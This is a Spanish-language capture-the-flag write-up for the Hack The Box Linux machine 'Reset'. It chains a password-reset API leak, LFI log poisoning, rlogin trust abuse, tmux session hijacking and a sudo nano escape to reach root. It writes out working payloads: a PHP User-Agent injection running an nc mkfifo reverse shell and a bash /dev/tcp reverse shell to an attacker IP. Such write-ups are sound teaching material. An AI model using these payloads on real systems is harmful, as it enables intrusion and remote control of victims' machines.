___
Tags: #cwes #reset #lfi #r-services #LogPoisoning #sudoersnano
___

# Reset

## Información General

**- Dificultad:** Easy <br>
**- Sistema operativo:** Linux <br>
**- Fecha de resolución:** 04/11/2026 <br>
**- Enlace:** [Reset](https://app.hackthebox.com/machines/Reset?tab=play_machine)

## Listado de Vulnerabilidades Identificadas

- **Exposición de Datos Sensibles en la API:** En la funcionalidad de restablecimiento de contraseña (`/reset_password.php`), el servidor devuelve directamente la nueva contraseña generada en formato JSON en lugar de enviarla de forma segura por correo electrónico, permitiendo obtener credenciales sin autenticación.
    
- **Inclusión de Archivos Locales (LFI):** El panel de administración (`/dashboard.php`) gestiona de forma insegura la lectura de archivos a través del parámetro `file`, lo que permite visualizar archivos críticos del sistema operativo.
    
- **Envenenamiento de Registros (Log Poisoning):** Combinando la vulnerabilidad LFI con los registros de acceso de Apache (`/var/log/apache2/access.log`), es posible inyectar código PHP malicioso en la cabecera `User-Agent` para conseguir ejecución remota de comandos (RCE) y obtener una shell inicial como el usuario `www-data`.
    
- **Uso de Servicios Heredados Inseguros (R-Services):** El sistema mantiene activos servicios obsoletos y sin cifrar como `rlogin` en los puertos 512-514, los cuales confían en las entradas del archivo `/etc/hosts.equiv`.
    
- **Mala Configuración de Permisos Sudoers:** El usuario `sadm` disponía de privilegios para ejecutar el editor de texto `nano` como superusuario (`root`) sobre el archivo `/etc/firewall.sh`, permitiendo utilizar las funciones internas del editor para escapar al sistema e invocar una terminal con privilegios totales
## Reconocimiento

**HTB** nos proporciona la ip de la máquina objetivo **10.129.234.130**

### Ping

Dependiendo del resultado podemos deducir si es una máquina linux o window, por ejemplo:

```
ping -c 1 10.129.234.130
```

**Su ttl es 63. Por tanto, es Linux**

## Enumeración

### Escaneo de puertos abiertos

#### Escaneo de puerto TCP

El comando que uso con nmap es:

```
sudo nmap -p- --open -sS -sC -sV --min-rate 2000 -n -Pn 10.129.234.130
```

```bash
PORT    STATE SERVICE VERSION
22/tcp  open  ssh     OpenSSH 8.9p1 Ubuntu 3ubuntu0.13 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   256 6a:16:1f:c8:fe:fd:e3:98:a6:85:cf:fe:7b:0e:60:aa (ECDSA)
|_  256 e4:08:cc:5f:8e:56:25:8f:38:c3:ec:df:b8:86:0c:69 (ED25519)
80/tcp  open  http    Apache httpd 2.4.52 ((Ubuntu))
|_http-title: Admin Login
| http-cookie-flags: 
|   /: 
|     PHPSESSID: 
|_      httponly flag not set
|_http-server-header: Apache/2.4.52 (Ubuntu)
512/tcp open  exec    netkit-rsh rexecd
513/tcp open  login?
514/tcp open  shell   Netkit rshd
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

| Open port | Service | Version                          |
| --------- | ------- | -------------------------------- |
| 22        | ssh     | OpenSSH 8.9p1 Ubuntu 3ubuntu0.13 |
| 80        | http    | Apache httpd 2.4.52              |
| 512       | exec    | netkit-rsh rexecd                |
| 513       | login?  | -                                |
| 514       | shell   | Netkit rshd                      |

Los servicios **R-Services** (puertos 512, 513, 514) se refieren principalmente a dos entornos: en **redes y sistemas**, son utilidades heredadas como el _Remote Registry_ o los _R-commands_ (rsh, rlogin, rexec) que permiten administrar y ejecutar comandos de forma remota, aunque representan un alto riesgo de seguridad por transmitir datos sin cifrar y suelen reemplazarse por SSH o WinRM; en **bases de datos**, hacen referencia a _SQL Server R Services_, una función de Microsoft que permite ejecutar scripts del lenguaje R directamente dentro del motor SQL para análisis estadístico y aprendizaje automático sin mover los datos.

### HTTP - 80

Al visitar el puerto 80 se encuentra una pagina web, se prueba un sqli.

<p align="center">
<img src="images/Reset web.png" width="600" alt="Resultado de Nmap">
</p>

En el apartada **Forgot Password?** se clikea, se prueba con el usuario **admin**, y se captura la petición con burpsuite

<p align="center">
<img src="images/Reset burpsuite.png" width="600" alt="Resultado de Nmap">
</p>

Se puede observar que el **Reponse** responde con la pass del usuario pedido. Esto ocurre por una **exposición de datos sensibles en la API** (fallo de diseño): al enviar `username=admin` a `/reset_password.php`, el servidor restablece la clave y, en lugar de enviarla por un canal seguro como un correo electrónico, devuelve directamente la nueva contraseña (`"new_password"`) en la respuesta JSON HTTP, permitiendo a cualquier usuario sin autenticar obtener las credenciales de la cuenta. 

Al ingresar las credenciales se obtiene el siguiente panel:

<p align="center">
<img src="images/Reset admin.png" width="600" alt="Resultado de Nmap">
</p>

Cuando se realiza la captura del panel anterior a burpsuite obtenemos el siguiente **Request**. Se encuentra una página (en este caso, `/dashboard.php`) que gestiona la lectura de archivos mediante un parámetro (por ejemplo, `file=...`).

<p align="center">
<img src="images/Reset burp.png" width="600" alt="Resultado de Nmap">
</p>

Se recuerda que Apache registra las peticiones HTTP y que los administradores suelen dejar los registros de acceso (`access.log`) en rutas predecibles (`/var/log/apache2/access.log`).

## Shell como www-data

### Explotación

#### Envenenamiento del Registro (Log Poisoning)

El parámetro **`User-Agent`** (resaltado en la línea 3) ha sido modificado de manera maliciosa para inyectar código PHP ejecutable en lugar del identificador de un navegador legítimo; esto provoca que el servidor web Apache guarde dicho código textualmente en su archivo de registros de acceso (`access.log`), logrando que, al combinarlo con la vulnerabilidad de inclusión de archivos locales (LFI) especificada en el cuerpo de la petición (`file=%2Fvar%2Flog%2Fapache2%2Faccess.log`), el motor de PHP lea el archivo de logs, interprete el código introducido en el `User-Agent` y permita ejecutar comandos de forma remota en el sistema operativo de la víctima.

<p align="center">
<img src="images/Reset grr.png" width="600" alt="Resultado de Nmap">
</p>

Se introduce el código ejecutable dentro de los archivos del servidor a través de una vía que él mismo guarde por obligación. Se envía una petición modificando la cabecera **`User-Agent`** con un comando de PHP diseñado para aceptaruna _reverse shell_.

```
User-Agent: <?php system('rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc <La IP De Kali> 4545 >/tmp/f'); ?>
```

Se forzó la aplicación a leer ese archivo de registro envenenado para que el motor de PHP procese el código que dejaste oculto. Por último, se envía  la petición final apuntando el parámetro de lectura (LFI) directamente al archivo de logs de Apache:

```
file=%2Fvar%2Flog%2Fapache2%2Faccess.log
```

En burpsuite el request se debería de quedar de la siguiente manera:

```bash
POST /dashboard.php HTTP/1.1
Host: 10.129.234.130
User-Agent: <?php system('rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc 10.10.14.157 4545 >/tmp/f'); ?>
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: en-US,en;q=0.9
Accept-Encoding: gzip, deflate, br
Content-Type: application/x-www-form-urlencoded
Content-Length: 40
Origin: http://10.129.234.130
Connection: keep-alive
Referer: http://10.129.234.130/dashboard.php
Cookie: PHPSESSID=e4hhp9h2r4kgg7c2f2ciep5cjp
Upgrade-Insecure-Requests: 1
Priority: u=0, i

file=%2Fvar%2Flog%2Fapache2%2Faccess.log
```

<p align="center">
<img src="images/Resetburpsuite.png" width="600" alt="Resultado de Nmap">
</p>

Antes de enviar la petición, se prepara el puerto de escucha en la terminal `nc -lvnp 4545`. Una vez enviada se obtiene la reverse shell.

<p align="center">
<img src="images/Reset reversehsrkl.png" width="600" alt="Resultado de Nmap">
</p>

En la siguiente ruta se obtiene la primera flag `cat /home/sadm/user.txt`

Se puede apreciar que el usuario **www-data** esta dentro en el grupo **Admin**

<p align="center">
<img src="images/Reset id.png" width="600" alt="Resultado de Nmap">
</p>

Para mejorar la **TTY** se usará el siguiente comando 
`python3 -c "import pty;pty.spawn('/bin/bash')"`

<p align="center">
<img src="images/Reset tty.png" width="600" alt="Resultado de Nmap">
</p>

## Shell como sadm

### ¿Recuerdan los servicios R?

Al revisar, identificamos los puertos 512-514 como sospechosos. El servicio R-Services utiliza `/etc/hosts.equiv` para determinar quién puede acceder sin contraseña. Verifiquemos esto:

<p align="center">
<img src="images/Reset sadm.png" width="600" alt="Resultado de Nmap">
</p>

El archivo permite el acceso sin contraseña a tres usuarios: root, local y sadm. El archivo es propiedad de root, por lo que no podemos modificarlo. Sin embargo, no necesitamos hacerlo; basta con ser el usuario "sadm".

A continuación pruebo este comando por si hay algún proceso abierto con el usuario **sadm**

```
ps auxww | grep sadm
```

Existe una sesión ` `tmux` ` en ejecución con sadm. Lo anotaré para más tarde.

<p align="center">
<img src="images/Reset sadm-2.png" width="600" alt="Resultado de Nmap">
</p>

### Creación de un usuario local y acceso

En nuestra máquina de ataque con kali, se crea un usuario local llamado "sadm" (con el mismo nombre de usuario = confiado en `/etc/hosts.equiv`), nos conectamos a través de él y utilizamos el comando "rlogin".

```
sudo useradd sadm

sudo passwd sadm 
```

Luego nos cambiamos a usuario **sadm**, se nos avisa que que el este usuario no tiene carpeta personal, pero aun así logramos cambiarnos

```
sudo su - sadm
```

<p align="center">
<img src="images/Reset sudo-ad.png" width="600" alt="Resultado de Nmap">
</p>

Se ejecuta el comando **`rlogin`** (Remote Login), que es una utilidad clásica de Unix para iniciar sesión en otra máquina de forma remota (muy similar a SSH, pero más antigua y totalmente insegura porque va sin cifrar).

```
rlogin 10.129.97.138
```

<p align="center">
<img src="images/Reset sadm-1.png" width="600" alt="Resultado de Nmap">
</p>

## Shell como root

### Enumeración

Como se anotó anteriormente, había una sesión " `tmux` " en funcionamiento como "radm". Tmux es una herramienta que permite crear múltiples ventanas y dividir ventanas dentro de una única sesión de terminal. Con una interfaz como radm, puedo ver esta sesión:

```
tmux ls
```

<p align="center">
<img src="images/Reset sesiontmux.png" width="600" alt="Resultado de Nmap">
</p>

El comando tmux a -t sadm_session se utiliza para reanudar (attach) una sesión de terminal virtual que ya estaba abierta y en ejecución en segundo plano bajo el nombre de sadm_session, permitiéndote recuperar exactamente el entorno de trabajo, los programas activos y las pestañas que tenías abiertas previamente en esa sesión de Tmux.

```
tmux a -t sadm_session
```

<p align="center">
<img src="images/Reset pass.png" width="600" alt="Resultado de Nmap">
</p>

Se obtiene la pass del usuario **sadm**:**7lE2PAfVHfjz4HpE**

Ahora que se conoce la contraseña del usuario se realiza este comando:

```
sudo -l
```

Se contempla una mala configuración de los permisos de superusuario (_sudoers_), que permitía al usuario `sadm` editar el archivo de configuración del cortafuegos (`/etc/firewall.sh`) utilizando el editor de texto **`nano`** con privilegios de `root`.

<p align="center">
<img src="images/Reset sudol.png" width="600" alt="Resultado de Nmap">
</p>

### Explotación

En esta [https://gtfobins.org/gtfobins/nano/#shell](página) explica como explotar el binario **nano**

<p align="center">
<img src="images/Reset nano.png" width="600" alt="Resultado de Nmap">
</p>

Como el binario nano tiene permiso de root, se intentará conseguir desde nano una terminal. El `^` se refiere a la tecla control del teclado, el siguiente comando que sigue es lo que activa una terminal como root.

```
sudo nano /etc/firewall.sh
^R^X
reset; sh 1>&0 2>&0
```

<p align="center">
<img src="images/Reset terminal desde nano.png" width="600" alt="Resultado de Nmap">
</p>

Para poder trabajar tranquilo se traslada esta terminal terminal a nuestra kali, se escribirá el siguiente comando en la terminal de nano

```
bash -c 'bash -i >& /dev/tcp/10.10.14.157/4888 0>&1'
```

En la kali

```
nc -lvnp 4888
```

<p align="center">
<img src="images/Reset id root.png" width="600" alt="Resultado de Nmap">
</p>

En la siguiente ruta se encontra la flag de root `cat /root/root_279e22f8.txt`

## Conclusión

La máquina **Reset** demuestra cómo una cadena de fallos de seguridad que abarca desde malas prácticas de diseño en el desarrollo web (como la exposición de contraseñas en respuestas de API y vulnerabilidades de LFI) hasta una deficiente configuración de privilegios en los comandos de superusuario (`sudo`) permite a un atacante escalar progresivamente desde el acceso inicial anónimo hasta comprometer por completo el sistema con privilegios de `root`.